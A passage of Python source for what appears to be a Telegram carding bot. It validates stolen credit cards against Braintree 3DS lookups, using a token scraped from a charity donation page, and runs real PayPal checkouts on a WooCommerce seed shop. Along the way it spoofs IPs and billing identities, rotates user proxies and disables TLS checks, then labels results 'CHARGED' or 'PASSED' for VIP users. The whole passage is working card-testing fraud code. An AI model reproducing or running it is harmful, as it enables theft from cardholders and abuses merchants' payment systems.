    if _BRAINTREE_AUTH_CACHE.get('auth') and now < _BRAINTREE_AUTH_CACHE.get('expires', 0):
        return _BRAINTREE_AUTH_CACHE['auth'], _BRAINTREE_AUTH_CACHE['merch']
    try:
        session = requests.Session()
        session.verify = False
        session.headers.update({
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-GB,en;q=0.9",
        })
        r = session.get(BRAINTREE_DONATE_URL, timeout=20)
        m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text)
        if not m:
            m = re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
        if m:
            token_b64 = m.group(1)
            try:
                decoded = base64.b64decode(token_b64).decode("utf-8")
                data = json.loads(decoded)
                auth = data.get("authorizationFingerprint", "")
                merch = data.get("merchantId", "")
                if auth and merch:
                    _BRAINTREE_AUTH_CACHE['auth'] = auth
                    _BRAINTREE_AUTH_CACHE['merch'] = merch
                    _BRAINTREE_AUTH_CACHE['expires'] = now + 1800
                    return auth, merch
            except Exception:
                pass
        return None, None
    except Exception:
        return None, None


def _braintree_bin_info(card_number):
    """BIN info للbraintree - cache منفصل"""
    bin_num = str(card_number)[:6]
    if bin_num in _BRAINTREE_BIN_CACHE:
        return _BRAINTREE_BIN_CACHE[bin_num]
    info = {'bin': bin_num, 'brand': '-', 'type': '-', 'level': '-',
            'bank': '-', 'country': '-', 'flag': '🏳️'}
    try:
        r = requests.get(f"https://bins.antipublic.cc/bins/{bin_num}", timeout=8, verify=False)
        if r.status_code == 200:
            d = r.json()
            info['brand'] = (d.get('brand') or '-').upper()
            info['type'] = (d.get('type') or '-').upper()
            info['level'] = (d.get('level') or '-').upper()
            info['bank'] = d.get('bank', '-') or '-'
            info['country'] = d.get('country_name', '-') or '-'
            info['flag'] = d.get('country_flag', '🏳️') or '🏳️'
    except Exception:
        pass
    _BRAINTREE_BIN_CACHE[bin_num] = info
    return info


def _braintree_check_card(card_input):
    """Braintree 3DS2 Checker"""
    start = time.time()
    try:
        parts = card_input.strip().replace('/', '|').split('|')
        if len(parts) < 4:
            return {'status': 'ERROR', 'message': 'Invalid format', 'card': card_input,
                    'enrolled': 'UNKNOWN', 'bin_info': {}, 'took': time.time() - start}
        cc = parts[0].strip()
        mm = parts[1].strip().zfill(2)
        yy = parts[2].strip()
        cvv = parts[3].strip()
        card_display = f"{cc}|{mm}|{yy}|{cvv}"
        bin_info = _braintree_bin_info(cc)

        session = requests.Session()
        session.verify = False

        auth, merch = _braintree_extract_auth()
        if not auth:
            return {'status': 'ERROR', 'message': 'Failed to extract auth', 'card': card_display,
                    'enrolled': 'UNKNOWN', 'bin_info': bin_info, 'took': time.time() - start}

        # Tokenize
        try:
            yy_full = ("20" + yy) if len(yy) == 2 else yy
            query = """mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
                tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
            }"""
            variables = {
                "input": {
                    "creditCard": {"number": cc, "expirationMonth": mm, "expirationYear": yy_full, "cvv": cvv},
                    "options": {"validate": False},
                }
            }
            headers = {
                "User-Agent": random.choice(USER_AGENTS),
                "Accept": "application/json",
                "Authorization": f"Bearer {auth}",
                "Braintree-Version": "2018-05-10",
                "Content-Type": "application/json",
            }
            body = {
                "clientSdkMetadata": {"source": "client", "integration": "custom", "sessionId": str(uuid.uuid4())},
                "query": query, "variables": variables, "operationName": "TokenizeCreditCard",
            }
            resp = session.post(BRAINTREE_GRAPHQL, headers=headers, json=body, timeout=30, verify=False)
            data = resp.json()
            if "errors" in data:
                return {'status': 'FAILED', 'message': data["errors"][0].get("message", "TOKEN_FAILED"),
                        'card': card_display, 'enrolled': 'UNKNOWN', 'bin_info': bin_info,
                        'took': time.time() - start}
            token = data["data"]["tokenizeCreditCard"]["token"]
        except Exception as e:
            return {'status': 'FAILED', 'message': str(e)[:100], 'card': card_display,
                    'enrolled': 'UNKNOWN', 'bin_info': bin_info, 'took': time.time() - start}

        # 3DS Lookup
        try:
            url = f"{BRAINTREE_API}/merchants/{merch}/client_api/v1/payment_methods/{token}/three_d_secure/lookup"
            payload = {
                "amount": "1.00", "browserColorDepth": 24, "browserJavaEnabled": False,
                "browserJavascriptEnabled": True, "browserLanguage": "en-GB",
                "browserScreenHeight": 800, "browserScreenWidth": 360, "browserTimeZone": -345,
                "deviceChannel": "Browser",
                "additionalInfo": {
                    "ipAddress": ".".join(str(random.randint(1, 254)) for _ in range(4)),
                    "billingLine1": "New York", "billingCity": "New York", "billingState": "NY",
                    "billingPostalCode": "10080", "billingCountryCode": "US",
                    "billingPhoneNumber": "998773772", "billingGivenName": "John",
                    "billingSurname": "Doe", "email": f"john{random.randint(100, 999)}@gmail.com",
                },
                "bin": cc[:6], "dfReferenceId": f"0_{uuid.uuid4()}",
                "clientMetadata": {
                    "requestedThreeDSecureVersion": "2", "sdkVersion": "web/3.115.1",
                    "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
                    "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
                    "issuerDeviceDataCollectionResult": True,
                },
                "authorizationFingerprint": auth, "braintreeLibraryVersion": "braintree/web/3.115.1",
                "_meta": {
                    "merchantAppId": "cllsupport.org.uk", "platform": "web", "sdkVersion": "3.115.1",
                    "source": "client", "integration": "custom", "integrationType": "custom",
                    "sessionId": str(uuid.uuid4()),
                },
            }
            resp = session.post(url, headers={
                "User-Agent": random.choice(USER_AGENTS),
                "Accept": "application/json",
                "Content-Type": "application/json",
            }, json=payload, timeout=45, verify=False)
            lookup = resp.json() if resp.status_code in [200, 201] and resp.text.strip() else {}
        except Exception:
            lookup = {}

        # Parse
        try:
            result_code = lookup["paymentMethod"]["threeDSecureInfo"]["status"]
        except Exception:
            lookup_str = json.dumps(lookup)
            result_code = "no_response"
            for code in BRAINTREE_STATUS_MAP:
                if code in lookup_str:
                    result_code = code
                    break

        status = BRAINTREE_STATUS_MAP.get(result_code, "UNKNOWN")

        try:
            enrolled_raw = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
            enrolled = "ENROLLED" if enrolled_raw == "Y" else ("NOT_ENROLLED" if enrolled_raw == "N" else "UNKNOWN")
        except Exception:
            enrolled_map = {
                "authenticate_successful": "ENROLLED", "authenticate_attempt_successful": "ENROLLED",
                "challenge_required": "ENROLLED", "authenticate_frictionless_failed": "ENROLLED",
                "lookup_card_error": "NOT_ENROLLED", "authenticate_rejected": "NOT_ENROLLED",
                "lookup_error": "NOT_ENROLLED", "authenticate_unavailable": "NOT_ENROLLED",
                "authenticate_error": "NOT_ENROLLED", "no_response": "UNKNOWN",
            }
            enrolled = enrolled_map.get(result_code, "UNKNOWN")

        return {'status': status, 'message': result_code, 'card': card_display,
                'enrolled': enrolled, 'bin_info': bin_info, 'took': time.time() - start}
    except Exception as e:
        return {'status': 'ERROR', 'message': str(e)[:100], 'card': card_input,
                'enrolled': 'UNKNOWN', 'bin_info': {}, 'took': time.time() - start}


def _build_braintree_msg(card, took, first_name, username, is_vip, status, real_response, enrolled, bin_info):
    """بناء رسالة Braintree"""
    brand = (bin_info.get('brand') or '-').upper()
    funding = (bin_info.get('type') or '-').upper()
    level = (bin_info.get('level') or '-').upper()
    bin_line = f"{brand} - {funding} - {level}"
    bank_line = f"{bin_info.get('bank', '-')} - {bin_info.get('flag', '🏳️')}"
    country_line = f"{bin_info.get('country', '-')} [ {bin_info.get('flag', '🏳️')} ]"

    user_display = first_name
    if is_vip:
        user_display += " . [𝗩𝗜𝗣]"
    elif username:
        user_display += f" . @{username}"

    if status == 'PASSED':
        header = "𝐏𝐀𝐒𝐒𝐄𝐃 ✅"
    elif status == 'OTP_REQUIRED':
        header = "𝐎𝐓𝐏 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃 🔐"
    elif status == 'NOT_ENROLLED':
        header = "𝐍𝐨𝐭 𝐄𝐧𝐫𝐨𝐥𝐥𝐞𝐝 ⚠️"
    else:
        header = "𝐄𝐑𝐑𝐎𝐑 ❌"

    return (
        f"<b>{header}</b>\n"
        f"\n"
        f"<b>𝗖𝗖</b> ⇾ <code>{card}</code>\n"
        f"<b>𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> ⇾ <code>{real_response}</code> \n"
        f"<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> ⇾ Braintree VBV \n"
        f"\n"
        f"<b>𝐁𝐢𝐧</b> ➜ {bin_line}\n"
        f"<b>𝐁𝐚𝐧𝐤</b> ➜ {bank_line}\n"
        f"<b>𝐂𝗼𝘂𝗻𝘁𝗿𝘆</b> ➜ {country_line}\n"
        f"\n"
        f"<b>𝗧𝗼𝗼𝗸</b> {took:.1f}𝐬\n"
        f"<b>𝗥𝗲𝗾 𝗕𝘆 :</b> ➪ {user_display}"
    )
    
# ═══════════════════════════════════════════════════════════════
#              💳 PAYPAL CHECKER FUNCTIONS
# ═══════════════════════════════════════════════════════════════

def _paypal_bin_info(card_number):
    bin_num = str(card_number)[:6]
    if bin_num in _PAYPAL_BIN_CACHE:
        return _PAYPAL_BIN_CACHE[bin_num]
    info = {'bin': bin_num, 'brand': '-', 'type': '-', 'level': '-',
            'bank': '-', 'country': '-', 'flag': '🏳️'}
    try:
        r = requests.get(f"https://bins.antipublic.cc/bins/{bin_num}",
                         timeout=8, verify=False)
        if r.status_code == 200:
            d = r.json()
            info['brand'] = (d.get('brand') or '-').upper()
            info['type'] = (d.get('type') or '-').upper()
            info['level'] = (d.get('level') or '-').upper()
            info['bank'] = d.get('bank', '-') or '-'
            info['country'] = d.get('country_name', '-') or '-'
            info['flag'] = d.get('country_flag', '🏳️') or '🏳️'
    except Exception:
        pass
    _PAYPAL_BIN_CACHE[bin_num] = info
    return info


def _paypal_parse_card(raw):
    parts = [p.strip() for p in raw.split("|")]
    if len(parts) != 4:
        raise ValueError("format: CC|MM|YY|CVV")
    cc = "".join(c for c in parts[0] if c.isdigit())
    mm = parts[1].zfill(2)
    yy = parts[2]
    cvv = "".join(c for c in parts[3] if c.isdigit())
    if len(yy) == 2:
        yy = "20" + yy
    elif len(yy) != 4:
        raise ValueError("year must be 2 or 4 digits")
    if not (13 <= len(cc) <= 19):
        raise ValueError(f"card length invalid: {len(cc)}")
    return cc, mm, f"{yy}-{mm}", cvv


def _paypal_extract_nonces(html_text):
    from urllib.parse import unquote
    html = unquote(html_text)
    store = re.search(r'"Nonce"\s*:\s*"([^"]+)"', html)
    wp = re.search(r'createNonceMiddleware\(["\']([^"\']+)["\']\)', html)
    return {"store_api_nonce": store.group(1) if store else None,
            "wp_api_nonce": wp.group(1) if wp else None}


def _paypal_extract_jwt(session, client_id, referer=PAYPAL_CHECKOUT):
    session_id = f'uid_{os.urandom(5).hex()}_{int(time.time() * 1000)}'
    url = (f'https://www.paypal.com/smart/card-field?type=number'
           f'&clientID={client_id}&sessionID={session_id}'
           f'&clientMetadataID={session_id}&env=production')
    resp = session.get(url, headers={'user-agent': PAYPAL_UA, 'referer': referer})
    hits = re.findall(r'A21[A-Za-z0-9_\-]{40,200}', resp.text)
    return (hits[0] if hits else ''), session_id, url


def _paypal_get_product_details(session, product_id):
    try:
        r = session.get(
            f'{PAYPAL_SITE}/wp-json/wc/store/v1/products/{product_id}',
            headers={'accept': 'application/json', 'user-agent': PAYPAL_UA},
            timeout=20
        )
        if r.status_code != 200:
            return None
        p = r.json()
        prices = p.get('prices', {})
        minor_unit = prices.get('currency_minor_unit', 2)
        price_minor = int(prices.get('price', '0'))
        price = price_minor / (10 ** minor_unit)
        return {
            'id': p.get('id'),
            'name': p.get('name', 'Unknown'),
            'price': price,
            'currency': prices.get('currency_code', 'GBP'),
            'in_stock': p.get('is_in_stock', True),
            'minor_unit': minor_unit,
        }
    except Exception:
        return None


def _paypal_get_cart_total(session, nonces):
    try:
        r = session.get(
            f'{PAYPAL_SITE}/wp-json/wc/store/v1/cart',
            headers={'accept': 'application/json',
                     'nonce': nonces['store_api_nonce'],
                     'referer': PAYPAL_CHECKOUT,
                     'user-agent': PAYPAL_UA},
            timeout=20
        )
        data = r.json()
        totals = data.get('totals', {})
        minor_unit = totals.get('currency_minor_unit', 2)
        total_minor = int(totals.get('total_price', '0'))
        total_float = total_minor / (10 ** minor_unit)
        return total_float, total_minor, minor_unit
    except Exception:
        return None, None, 2


def _paypal_check_card(card_input):
    """فحص كارت PayPal - نسخة متزامنة للـ executor"""
    start = time.time()
    try:
        cc, mm, full_exp, cvv = _paypal_parse_card(card_input)
    except ValueError as e:
        return {'status': 'ERROR', 'message': str(e)[:100], 'card': card_input,
                'enrolled': 'UNKNOWN', 'bin_info': {}, 'took': time.time() - start}

    bin_info = _paypal_bin_info(cc)
    card_display = f"{cc}|{mm}|{full_exp.split('-')[0][-2:]}|{cvv}"

    try:
        s = requests.Session()
        s.verify = False
        s.headers.update({'user-agent': PAYPAL_UA})

        # STEP 1: Add to cart
        try:
            headers = {
                'accept': '*/*',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': PAYPAL_SITE,
                'referer': f'{PAYPAL_SITE}/category-organic-herb-seed/',
                'user-agent': PAYPAL_UA,
                'x-requested-with': 'XMLHttpRequest',
            }
            data = {
                f'wcpt_payload[products][{PAYPAL_FIXED_PRODUCT_ID}]': '1',
                'wcpt_payload[wcpt_cart_call_id]': '1',
                'wcpt_payload[cart_widget_permitted]': 'true',
                'lang': '',
            }
            s.post(f'{PAYPAL_SITE}/', params={'wc-ajax': 'wcpt_cart'},
                   headers=headers, data=data, timeout=30)
        except Exception as e:
            return {'status': 'ERROR', 'message': f'cart: {str(e)[:80]}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        # STEP 2: Load checkout
        try:
            r = s.get(PAYPAL_CHECKOUT, headers={
                'accept': 'text/html',
                'referer': f'{PAYPAL_SITE}/category-organic-herb-seed/',
                'user-agent': PAYPAL_UA,
            }, timeout=30)
            nonces = _paypal_extract_nonces(r.text)
        except Exception as e:
            return {'status': 'ERROR', 'message': f'checkout: {str(e)[:80]}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        if not nonces['store_api_nonce'] or not nonces['wp_api_nonce']:
            return {'status': 'ERROR', 'message': 'nonces missing',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        # STEP 2.5: Get cart total
        cart_total_float, cart_total_minor, _ = _paypal_get_cart_total(s, nonces)
        REAL_PRICE = cart_total_float if cart_total_float else 0
        EXPECTED_TOTAL_MINOR = cart_total_minor if cart_total_minor else int(REAL_PRICE * 100)

        # STEP 3: Update address
        try:
            headers = {
                'accept': 'application/json, */*;q=0.1',
                'content-type': 'application/json',
                'nonce': nonces['store_api_nonce'],
                'origin': PAYPAL_SITE,
                'referer': PAYPAL_CHECKOUT,
                'user-agent': PAYPAL_UA,
                'x-wp-nonce': nonces['wp_api_nonce'],
            }
            addr = {
                'billing_address': {**PAYPAL_BILLING, 'company': ''},
                'shipping_address': {k: v for k, v in PAYPAL_BILLING.items() if k != 'email'},
            }
            body = {'requests': [{
                'path': '/wc/store/v1/cart/update-customer',
                'method': 'POST', 'data': addr, 'cache': 'no-store',
                'body': addr,
                'headers': {'Nonce': nonces['store_api_nonce']},
            }]}
            r = s.post(f'{PAYPAL_SITE}/wp-json/wc/store/v1/batch',
                       params={'_locale': 'site'}, headers=headers, json=body, timeout=30)
        except Exception as e:
            return {'status': 'ERROR', 'message': f'address: {str(e)[:80]}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        # STEP 4: Create PayPal order
        try:
            headers = {
                'accept': 'application/json, */*;q=0.1',
                'content-type': 'application/json',
                'origin': PAYPAL_SITE,
                'referer': PAYPAL_CHECKOUT,
                'user-agent': PAYPAL_UA,
                'x-wp-nonce': nonces['wp_api_nonce'],
            }
            body = {
                'payment_method': 'ppcp_card',
                'ppcp_card_save_payment': False,
                'address_provided': True,
                'checkout_blocks': True,
                'context': 'checkout',
                'shipping_first_name':  PAYPAL_BILLING['first_name'],
                'shipping_last_name':   PAYPAL_BILLING['last_name'],
                'shipping_address_1':   PAYPAL_BILLING['address_1'],
                'shipping_address_2':   PAYPAL_BILLING['address_2'],
                'shipping_postcode':    PAYPAL_BILLING['postcode'],
                'shipping_city':        PAYPAL_BILLING['city'],
                'shipping_state':       PAYPAL_BILLING['state'],
                'shipping_country':     PAYPAL_BILLING['country'],
                'billing_first_name':   PAYPAL_BILLING['first_name'],
                'billing_last_name':    PAYPAL_BILLING['last_name'],
                'billing_address_1':    PAYPAL_BILLING['address_1'],
                'billing_address_2':    PAYPAL_BILLING['address_2'],
                'billing_postcode':     PAYPAL_BILLING['postcode'],
                'billing_city':         PAYPAL_BILLING['city'],
                'billing_state':        PAYPAL_BILLING['state'],
                'billing_country':      PAYPAL_BILLING['country'],
                'billing_email':        PAYPAL_BILLING['email'],
                'billing_phone':        PAYPAL_BILLING['phone'],
                'billing_company':      '',
            }
            r = s.post(f'{PAYPAL_SITE}/',
                       params={'wc-ajax': 'wc_ppcp_frontend_request',
                               'path': '/wc-ppcp/v1/cart/order',
                               '_locale': 'user'},
                       headers=headers, json=body, timeout=30)
            pp_resp = r.json()
            if isinstance(pp_resp, str):
                order_key = pp_resp.strip()
            elif isinstance(pp_resp, dict):
                order_key = (pp_resp.get('id') or pp_resp.get('order_id')
                             or (pp_resp.get('data') or {}).get('id'))
            else:
                order_key = str(pp_resp).strip()
            if not order_key:
                return {'status': 'ERROR', 'message': 'no order_key',
                        'card': card_display, 'enrolled': 'UNKNOWN',
                        'bin_info': bin_info, 'took': time.time() - start}
        except Exception as e:
            return {'status': 'ERROR', 'message': f'order: {str(e)[:80]}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        # STEP 5: Get Bearer JWT
        try:
            bearer, session_id, _ = _paypal_extract_jwt(s, PAYPAL_CLIENT_ID)
            if not bearer:
                return {'status': 'DECLINED', 'message': 'no JWT',
                        'card': card_display, 'enrolled': 'UNKNOWN',
                        'bin_info': bin_info, 'took': time.time() - start}
        except Exception as e:
            return {'status': 'ERROR', 'message': f'jwt: {str(e)[:80]}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        # STEP 6: Confirm card
        try:
            headers = {
                'accept': 'application/json',
                'authorization': f'Bearer {bearer}',
                'content-type': 'application/json',
                'origin': 'https://www.paypal.com',
                'paypal-client-metadata-id': session_id,
                'prefer': 'return=representation',
                'referer': 'https://www.paypal.com/',
                'user-agent': PAYPAL_UA,
            }
            body = {
                'payment_source': {'card': {
                    'number': cc,
                    'security_code': cvv,
                    'expiry': full_exp,
                    'billing_address': {
                        'address_line_1': PAYPAL_BILLING['address_1'],
                        'admin_area_1':   PAYPAL_BILLING['state'],
                        'admin_area_2':   PAYPAL_BILLING['city'],
                        'postal_code':    PAYPAL_BILLING['postcode'],
                        'country_code':   PAYPAL_BILLING['country'],
                    },
                    'name': f"{PAYPAL_BILLING['first_name'].upper()} {PAYPAL_BILLING['last_name'].upper()}",
                }},
            }
            r = s.post(
                f'https://www.paypal.com/v2/checkout/orders/{order_key}/confirm-payment-source',
                headers=headers, json=body, timeout=45,
            )
            confirm = r.json() if r.text.strip() else {}
        except Exception as e:
            return {'status': 'ERROR', 'message': f'confirm: {str(e)[:80]}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        status_pp = (confirm.get('status') or '').upper()

        # Check for issues
        for d in confirm.get('details') or []:
            if isinstance(d, dict) and d.get('issue'):
                return {'status': 'DECLINED',
                        'message': f"{d.get('issue')} — {d.get('description', '')}",
                        'card': card_display, 'enrolled': 'UNKNOWN',
                        'bin_info': bin_info, 'took': time.time() - start}

        if r.status_code >= 400 or confirm.get('name'):
            return {'status': 'DECLINED',
                    'message': confirm.get('message') or confirm.get('name') or f"HTTP {r.status_code}",
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        if status_pp not in ('APPROVED', 'COMPLETED', 'PAYER_ACTION_REQUIRED'):
            return {'status': 'DECLINED',
                    'message': f"PayPal: {status_pp or 'UNKNOWN'}",
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        order_key = confirm.get('id') or order_key

        # STEP 7: Final checkout
        try:
            headers = {
                'accept': 'application/json, */*;q=0.1',
                'content-type': 'application/json',
                'nonce': nonces['store_api_nonce'],
                'origin': PAYPAL_SITE,
                'referer': PAYPAL_CHECKOUT,
                'user-agent': PAYPAL_UA,
                'x-wp-nonce': nonces['wp_api_nonce'],
            }
            body = {
                'additional_fields': {},
                'billing_address': {**PAYPAL_BILLING, 'company': ''},
                'create_account': False,
                'customer_note': '',
                'customer_password': '',
                'extensions': {
                    'woocommerce/order-attribution': {
                        'source_type': 'typein',
                        'referrer': f'{PAYPAL_SITE}/shop-page/',
                        'session_entry': f'{PAYPAL_SITE}/shop-page/',
                        'session_start_time': '2026-11-07 15:46:21',
                        'session_pages': '9',
                        'session_count': '1',
                        'user_agent': PAYPAL_UA,
                    },
                },
                'shipping_address': {k: v for k, v in PAYPAL_BILLING.items() if k != 'email'},
                'expected_total': str(EXPECTED_TOTAL_MINOR),
                'payment_method': 'ppcp_card',
                'payment_data': [
                    {'key': 'ppcp_card_payment_token',   'value': order_key},
                    {'key': 'ppcp_card_paypal_order_id', 'value': order_key},
                    {'key': 'wc-ppcp_card-new-payment-method', 'value': False},
                ],
            }
            r = s.post(f'{PAYPAL_SITE}/wp-json/wc/store/v1/checkout',
                       params={'_locale': 'site'}, headers=headers, json=body, timeout=45)
            final = r.json() if r.text.strip() else {}
        except Exception as e:
            return {'status': 'ERROR', 'message': f'checkout: {str(e)[:80]}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        # Analyze
        if r.status_code in (200, 201) and final.get('payment_result'):
            pr = final['payment_result']
            pstatus = (pr.get('payment_status') or '').lower()
            if pstatus in ('success', 'completed', 'processing', 'pending'):
                return {'status': 'CHARGED',
                        'message': pr.get('payment_status', 'success'),
                        'card': card_display, 'enrolled': 'ENROLLED',
                        'bin_info': bin_info, 'took': time.time() - start,
                        'price': REAL_PRICE, 'currency': 'GBP'}

        if r.status_code in (200, 201) and (final.get('order_id') or final.get('id')):
            ostatus = (final.get('status') or '').lower()
            if ostatus in ('processing', 'completed', 'on-hold', 'pending'):
                return {'status': 'CHARGED',
                        'message': final.get('status', 'processing'),
                        'card': card_display, 'enrolled': 'ENROLLED',
                        'bin_info': bin_info, 'took': time.time() - start,
                        'price': REAL_PRICE, 'currency': 'GBP'}

        msg = str(final.get('message') or '')
        code = str(final.get('code') or '')
        if 'ORDER_NOT_APPROVED' in msg.upper() or 'ORDER_NOT_APPROVED' in code.upper():
            return {'status': 'DECLINED', 'message': 'ORDER_NOT_APPROVED',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        if r.status_code >= 400 or final.get('code'):
            reason = msg.split('Reason:', 1)[-1].strip() if 'Reason:' in msg else msg
            return {'status': 'DECLINED', 'message': reason or f'HTTP {r.status_code}',
                    'card': card_display, 'enrolled': 'UNKNOWN',
                    'bin_info': bin_info, 'took': time.time() - start}

        return {'status': 'DECLINED', 'message': f'HTTP {r.status_code}',
                'card': card_display, 'enrolled': 'UNKNOWN',
                'bin_info': bin_info, 'took': time.time() - start}

    except Exception as e:
        logger.error(f"[PAYPAL] ERROR: {type(e).__name__}: {e}")
        return {'status': 'ERROR', 'message': str(e)[:100], 'card': card_input,
                'enrolled': 'UNKNOWN', 'bin_info': {}, 'took': time.time() - start}


def _build_paypal_msg(card, took, first_name, username, is_vip, status, message, bin_info, price=None):
    brand = (bin_info.get('brand') or '-').upper()
    funding = (bin_info.get('type') or '-').upper()
    level = (bin_info.get('level') or '-').upper()
    bin_line = f"{brand} - {funding} - {level}"
    bank_line = f"{bin_info.get('bank', '-')} - {bin_info.get('flag', '🏳️')}"
    country_line = f"{bin_info.get('country', '-')} [ {bin_info.get('flag', '🏳️')} ]"

    user_display = first_name
    if is_vip:
        user_display += " . [𝗩𝗜𝗣]"
    elif username:
        user_display += f" . @{username}"

    if status == 'CHARGED':
        header = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝 💎"
    elif status == 'APPROVED':
        header = "𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 ✅"
    elif status == 'DECLINED':
        header = "𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝 ❌"
    else:
        header = "𝐄𝐫𝐫𝐨𝐫 ⚠️"

    price_line = f"<b>𝗣𝗿𝗶𝗰𝗲</b> ⇾ £{price:.2f}\n" if price else ""

    return (
        f"<b>{header}</b>\n"
        f"\n"
        f"<b>𝗖𝗖</b> ⇾ <code>{card}</code>\n"
        f"<b>𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> ⇾ <code>{message}</code>\n"
        f"<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> ⇾ PayPal\n"
        f"{price_line}"
        f"\n"
        f"<b>𝐁𝐢𝐧</b> ➜ {bin_line}\n"
        f"<b>𝐁𝐚𝐧𝐤</b> ➜ {bank_line}\n"
        f"<b>𝐂𝗼𝘂𝗻𝘁𝗿𝘆</b> ➜ {country_line}\n"
        f"\n"
        f"<b>𝗧𝗼𝗼𝗸</b> {took:.1f}𝐬\n"
        f"<b>𝗥𝗲𝗾 𝗕𝘆 :</b> ➪ {user_display}"
    )    
    
# ═══════════════════════════════════════════════════════════════
#         🔌 PROXY SYSTEM
# ═══════════════════════════════════════════════════════════════

def get_user_proxy_file(user_id):
    return os.path.join(USER_PROXY_DIR, f"proxy_{user_id}.txt")


def load_user_proxies(user_id):
    file_path = get_user_proxy_file(user_id)
    if not os.path.exists(file_path):
        return []
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip() and not line.startswith('#')]
    except Exception:
        return []


def save_user_proxies(user_id, proxies):
    file_path = get_user_proxy_file(user_id)
    with open(file_path, 'w', encoding='utf-8') as f:
        for proxy in proxies:
            f.write(f"{proxy}\n")


def add_user_proxy(user_id, proxy):
    proxies = load_user_proxies(user_id)
    if proxy not in proxies:
        proxies.append(proxy)
        save_user_proxies(user_id, proxies)
        return True
    return False


def add_user_proxies(user_id, proxies_list):
    current = load_user_proxies(user_id)
    added = []
    for p in proxies_list:
        if p not in current:
            current.append(p)
            added.append(p)
    save_user_proxies(user_id, current)
    return added


def remove_user_proxy(user_id, proxy):
    proxies = load_user_proxies(user_id)
    if proxy in proxies:
        proxies.remove(proxy)
        save_user_proxies(user_id, proxies)
        return True
    return False


def clear_user_proxies(user_id):
    file_path = get_user_proxy_file(user_id)
    if os.path.exists(file_path):
        os.remove(file_path)
        return True
    return False


def get_user_proxy_count(user_id):
    return len(load_user_proxies(user_id))


def parse_proxy(proxy_str):
    if not proxy_str or not isinstance(proxy_str, str):
        return None
    original = proxy_str.strip()
    if not original or original.startswith('#'):
        return None
    scheme = 'http'
    raw = original
    if '://' in raw:
        scheme_part, raw = raw.split('://', 1)
        scheme_part = scheme_part.lower().strip()
        if scheme_part in ('http', 'https', 'socks4', 'socks4a', 'socks5', 'socks5h'):
            scheme = scheme_part
        else:
            scheme = 'http'
    username = None
    password = None
    host = None
    port = None
    try:
        if '@' in raw:
            auth, hostport = raw.rsplit('@', 1)
            if ':' in auth:
                username, password = auth.split(':', 1)
            else:
                username = auth
            if ':' in hostport:
                host, port = hostport.rsplit(':', 1)
            else:
                return None
        else:
            parts = raw.split(':')
            if len(parts) == 2:
                host, port = parts
            elif len(parts) == 3:
                host, port, username = parts
            elif len(parts) == 4:
                host, port, username, password = parts
            else:
                return None
        if not host or not port:
            return None
        host = host.strip()
        port = int(port.strip())
        if port < 1 or port > 65535:
            return None
        if username and password:
            url = f"{scheme}://{username}:{password}@{host}:{port}"
        elif username:
            url = f"{scheme}://{username}@{host}:{port}"
        else:
            url = f"{scheme}://{host}:{port}"
        return {
            'raw': original, 'scheme': scheme, 'host': host, 'port': port,
            'username': username, 'password': password, 'url': url,
        }
    except (ValueError, IndexError):
        return None


async def test_proxy(proxy_str, timeout_per_url=15):
    import socket
    import ipaddress
    start = time.time()
    parsed = parse_proxy(proxy_str)
    if not parsed:
        return {'proxy': proxy_str, 'status': 'dead', 'latency_ms': 0,
                'external_ip': None, 'error': 'invalid_format'}
    host = parsed['host']
    try:
        ipaddress.ip_address(host)
    except ValueError:
        try:
            resolved = socket.gethostbyname(host)
            if resolved:
                parsed['host'] = resolved
                scheme = parsed['scheme']
                if parsed['username'] and parsed['password']:
                    parsed['url'] = f"{scheme}://{parsed['username']}:{parsed['password']}@{resolved}:{parsed['port']}"
                elif parsed['username']:
                    parsed['url'] = f"{scheme}://{parsed['username']}@{resolved}:{parsed['port']}"
                else:
                    parsed['url'] = f"{scheme}://{resolved}:{parsed['port']}"
        except socket.gaierror:
            return {'proxy': proxy_str, 'status': 'dead',
                    'latency_ms': int((time.time() - start) * 1000),
                    'external_ip': None, 'error': f'dns_failed: cannot resolve {host}'}

    def _tcp_check():
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            result = sock.connect_ex((parsed['host'], parsed['port']))
            sock.close()
            return result == 0
        except Exception:
            return False

    loop = asyncio.get_event_loop()
